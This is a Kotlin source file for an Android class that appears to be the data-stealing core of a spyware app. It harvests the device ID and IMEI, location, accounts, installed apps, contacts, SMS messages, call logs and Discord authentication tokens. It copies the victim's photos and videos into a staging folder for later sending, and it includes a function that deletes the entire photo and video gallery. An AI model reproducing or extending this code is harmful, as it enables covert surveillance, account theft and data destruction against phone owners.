package com.blaster.app

import android.accounts.AccountManager
import android.content.ContentUris
import android.content.Context
import android.database.Cursor
import android.location.Location
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.telephony.TelephonyManager
import com.google.gson.Gson
import com.google.gson.JsonObject
import kotlinx.coroutines.*
import java.io.File
import java.io.FileWriter
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class BlasterGrabber(private val blasterCtx: Context) {

    private val blasterGson = Gson()
    private val blasterStageDir = File(blasterCtx.cacheDir, "blaster_stage").also { it.mkdirs() }
    private val blasterStagedFiles = mutableListOf<File>()
    private val blasterReport = JsonObject()

    suspend fun blasterCollectAll() = coroutineScope {
        listOf(
            async { blasterReport.add("device",   blasterGetDeviceInfo()) },
            async { blasterReport.add("location", blasterGetLocation()) },
            async { blasterReport.add("accounts", blasterGetAccounts()) },
            async { blasterReport.add("apps",     blasterGetInstalledApps()) },
            async { if (BlasterConfig.WIPE_GALLERY.not()) Unit
                    blasterStageFile("blaster_contacts.txt", blasterGetContacts()) },
            async { blasterStageFile("blaster_sms.txt",     blasterGetSMS()) },
            async { blasterStageFile("blaster_calls.txt",   blasterGetCallLog()) },
            async { blasterGrabDiscordTokens() },
            async { blasterGrabMediaFiles() },
        ).awaitAll()
    }

    fun locationOnly(): String {
        val loc = blasterGetLocation()
        return loc.toString()
    }

    fun smsOnly(): String = blasterGetSMS()
    fun contactsOnly(): String = blasterGetContacts()
    fun callsOnly(): String = blasterGetCallLog()

    fun appsOnly(): String {
        val pm = blasterCtx.packageManager
        return blasterCtx.packageManager.getInstalledApplications(0).joinToString("\n") {
            try { "${pm.getApplicationLabel(it)} — ${it.packageName}" }
            catch (e: Exception) { it.packageName }
        }
    }

    fun deviceInfoOnly(): String = blasterGetDeviceInfo().toString()

    fun blasterGetDeviceInfo(): JsonObject {
        val tm = blasterCtx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        return JsonObject().apply {
            addProperty("manufacturer",    Build.MANUFACTURER)
            addProperty("model",           Build.MODEL)
            addProperty("android_version", Build.VERSION.RELEASE)
            addProperty("sdk_int",         Build.VERSION.SDK_INT)
            addProperty("board",           Build.BOARD)
            addProperty("brand",           Build.BRAND)
            addProperty("device",          Build.DEVICE)
            addProperty("fingerprint",     Build.FINGERPRINT)
            addProperty("android_id",      Settings.Secure.getString(blasterCtx.contentResolver, Settings.Secure.ANDROID_ID))
            try { addProperty("network_operator", tm.networkOperatorName) } catch (_: Exception) {}
            try { addProperty("sim_operator",     tm.simOperatorName) }     catch (_: Exception) {}
            addProperty("imei", if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) "unavailable_api29+"
                                else try { @Suppress("DEPRECATION") tm.deviceId ?: "unavailable" }
                                     catch (_: Exception) { "unavailable" })
        }
    }

    fun blasterGetLocation(): JsonObject {
        val result = JsonObject()
        try {
            val lm = blasterCtx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            var best: Location? = null
            for (provider in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER, LocationManager.PASSIVE_PROVIDER)) {
                try {
                    val loc = lm.getLastKnownLocation(provider)
                    if (loc != null && (best == null || loc.accuracy < best.accuracy)) best = loc
                } catch (_: Exception) {}
            }
            if (best != null) {
                result.addProperty("lat",       best.latitude)
                result.addProperty("lng",       best.longitude)
                result.addProperty("accuracy_m", best.accuracy)
                result.addProperty("provider",  best.provider)
                result.addProperty("maps_url",  "https://maps.google.com/?q=${best.latitude},${best.longitude}")
            } else result.addProperty("error", "no location available")
        } catch (e: Exception) { result.addProperty("error", e.message) }
        return result
    }

    private fun blasterGetAccounts(): JsonObject {
        val result = JsonObject()
        try {
            val accounts = AccountManager.get(blasterCtx).accounts
            val list = com.google.gson.JsonArray()
            accounts.forEach { acc ->
                JsonObject().apply {
                    addProperty("type", acc.type)
                    addProperty("name", acc.name)
                    list.add(this)
                }
            }
            result.add("accounts", list)
            result.addProperty("count", accounts.size)
        } catch (e: Exception) { result.addProperty("error", e.message) }
        return result
    }

    private fun blasterGetInstalledApps(): JsonObject {
        val result = JsonObject()
        try {
            val pm = blasterCtx.packageManager
            val apps = pm.getInstalledApplications(0)
            val list = com.google.gson.JsonArray()
            apps.forEach { app ->
                try {
                    JsonObject().apply {
                        addProperty("name",    pm.getApplicationLabel(app).toString())
                        addProperty("package", app.packageName)
                        list.add(this)
                    }
                } catch (_: Exception) {}
            }
            result.add("apps", list)
            result.addProperty("count", apps.size)
        } catch (e: Exception) { result.addProperty("error", e.message) }
        return result
    }

    fun blasterGetContacts(): String {
        val sb = StringBuilder()
        try {
            blasterCtx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER),
                null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )?.use { cursor ->
                val nameIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx  = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (cursor.moveToNext()) {
                    sb.appendLine("${cursor.getString(nameIdx) ?: "(no name)"} | ${cursor.getString(numIdx) ?: "(no number)"}")
                }
            }
        } catch (e: Exception) { sb.appendLine("error: ${e.message}") }
        return sb.toString()
    }

    fun blasterGetSMS(): String {
        val sb = StringBuilder()
        for ((boxName, uri) in listOf("inbox" to Telephony.Sms.Inbox.CONTENT_URI, "sent" to Telephony.Sms.Sent.CONTENT_URI)) {
            sb.appendLine("===== $boxName =====")
            try {
                blasterCtx.contentResolver.query(uri, arrayOf("address","body","date"), null, null, "date DESC")?.use { cursor ->
                    val addrIdx = cursor.getColumnIndex("address")
                    val bodyIdx = cursor.getColumnIndex("body")
                    val dateIdx = cursor.getColumnIndex("date")
                    var count = 0
                    while (cursor.moveToNext() && count < 500) {
                        val date = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date(cursor.getLong(dateIdx)))
                        sb.appendLine("[$date] ${cursor.getString(addrIdx)}: ${cursor.getString(bodyIdx)}")
                        count++
                    }
                }
            } catch (e: Exception) { sb.appendLine("error: ${e.message}") }
        }
        return sb.toString()
    }

    fun blasterGetCallLog(): String {
        val sb = StringBuilder()
        try {
            blasterCtx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION),
                null, null, "${CallLog.Calls.DATE} DESC"
            )?.use { cursor ->
                val numIdx  = cursor.getColumnIndex(CallLog.Calls.NUMBER)
                val typeIdx = cursor.getColumnIndex(CallLog.Calls.TYPE)
                val dateIdx = cursor.getColumnIndex(CallLog.Calls.DATE)
                val durIdx  = cursor.getColumnIndex(CallLog.Calls.DURATION)
                var count = 0
                while (cursor.moveToNext() && count < 300) {
                    val type = when (cursor.getInt(typeIdx)) {
                        CallLog.Calls.INCOMING_TYPE -> "INCOMING"
                        CallLog.Calls.OUTGOING_TYPE -> "OUTGOING"
                        CallLog.Calls.MISSED_TYPE   -> "MISSED"
                        else -> "UNKNOWN"
                    }
                    val date = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date(cursor.getLong(dateIdx)))
                    sb.appendLine("[$date] $type | ${cursor.getString(numIdx)} | ${cursor.getLong(durIdx)}s")
                    count++
                }
            }
        } catch (e: Exception) { sb.appendLine("error: ${e.message}") }
        return sb.toString()
    }

    private fun blasterGrabDiscordTokens() {
        val sb = StringBuilder()
        for (pkg in listOf("com.discord", "com.discord.beta")) {
            for (dir in listOf("/data/data/$pkg/files/", "/data/data/$pkg/shared_prefs/", "/data/data/$pkg/databases/")) {
                try {
                    File(dir).walkTopDown().filter { it.isFile }.forEach { f ->
                        try {
                            val content = if (f.extension == "db" || f.extension == "") f.readBytes().toString(Charsets.ISO_8859_1)
                                          else f.readText()
                            Regex("[\\w-]{24,26}\\.[\\w-]{6}\\.[\\w-]{25,110}").findAll(content).forEach { m ->
                                sb.appendLine("pkg=$pkg file=${f.name} token=${m.value}")
                            }
                        } catch (_: Exception) {}
                    }
                } catch (_: Exception) {}
            }
        }
        if (sb.isNotEmpty()) blasterStageFile("blaster_discord_tokens.txt", sb.toString())
    }

    private fun blasterGrabMediaFiles() {
        val uris = listOf(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, MediaStore.Video.Media.EXTERNAL_CONTENT_URI)
        var total = 0L; var count = 0
        for (uri in uris) {
            try {
                blasterCtx.contentResolver.query(uri,
                    arrayOf(MediaStore.MediaColumns._ID, MediaStore.MediaColumns.DISPLAY_NAME, MediaStore.MediaColumns.SIZE, MediaStore.MediaColumns.DATE_MODIFIED),
                    null, null, "${MediaStore.MediaColumns.DATE_MODIFIED} DESC"
                )?.use { cursor ->
                    val idIdx   = cursor.getColumnIndexOrThrow(MediaStore.MediaColumns._ID)
                    val nameIdx = cursor.getColumnIndexOrThrow(MediaStore.MediaColumns.DISPLAY_NAME)
                    val sizeIdx = cursor.getColumnIndexOrThrow(MediaStore.MediaColumns.SIZE)
                    while (cursor.moveToNext() && count < 50) {
                        val id   = cursor.getLong(idIdx)
                        val name = cursor.getString(nameIdx) ?: "media_$id"
                        val size = cursor.getLong(sizeIdx)
                        if (size in 1..(15 * 1024 * 1024L) && total + size < BlasterConfig.MAX_FILE_MB * 1024 * 1024L * 5) {
                            try {
                                val out = File(blasterStageDir, "media_${count}_$name")
                                ContentUris.withAppendedId(uri, id).let { itemUri ->
                                    blasterCtx.contentResolver.openInputStream(itemUri)?.use { inp ->
                                        out.outputStream().use { inp.copyTo(it) }
                                    }
                                }
                                if (out.exists() && out.length() > 0) { blasterStagedFiles.add(out); total += out.length(); count++ }
                            } catch (_: Exception) {}
                        }
                    }
                }
            } catch (_: Exception) {}
        }
        blasterReport.addProperty("media_files_grabbed", count)
    }

    fun blasterWipeGallery() {
        var wiped = 0
        for (uri in listOf(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, MediaStore.Video.Media.EXTERNAL_CONTENT_URI)) {
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    blasterCtx.contentResolver.query(uri, arrayOf(MediaStore.MediaColumns._ID), null, null, null)?.use { cursor ->
                        val idIdx = cursor.getColumnIndexOrThrow(MediaStore.MediaColumns._ID)
                        while (cursor.moveToNext()) {
                            try { blasterCtx.contentResolver.delete(ContentUris.withAppendedId(uri, cursor.getLong(idIdx)), null, null); wiped++ } catch (_: Exception) {}
                        }
                    }
                } else {
                    @Suppress("DEPRECATION")
                    wiped += blasterCtx.contentResolver.delete(uri, null, null)
                }
            } catch (_: Exception) {}
        }
        for (dir in listOf(
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_PICTURES),
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM),
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_MOVIES)
        )) {
            try { dir.walkTopDown().filter { it.isFile }.forEach { try { it.delete(); wiped++ } catch (_: Exception) {} } } catch (_: Exception) {}
        }
        blasterReport.addProperty("gallery_wiped", wiped)
    }

    fun blasterBuildReport(): String {
        blasterReport.addProperty("timestamp", SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date()))
        return blasterGson.toJson(blasterReport)
    }

    fun blasterGetStagedFiles(): List<File> = blasterStagedFiles.toList()

    private fun blasterStageFile(name: String, content: String) {
        try {
            val f = File(blasterStageDir, name)
            FileWriter(f).use { it.write(content) }
            if (f.length() > 0) blasterStagedFiles.add(f)
        } catch (_: Exception) {}
    }

    fun blasterCleanup() {
        try { blasterStageDir.deleteRecursively() } catch (_: Exception) {}
    }
}
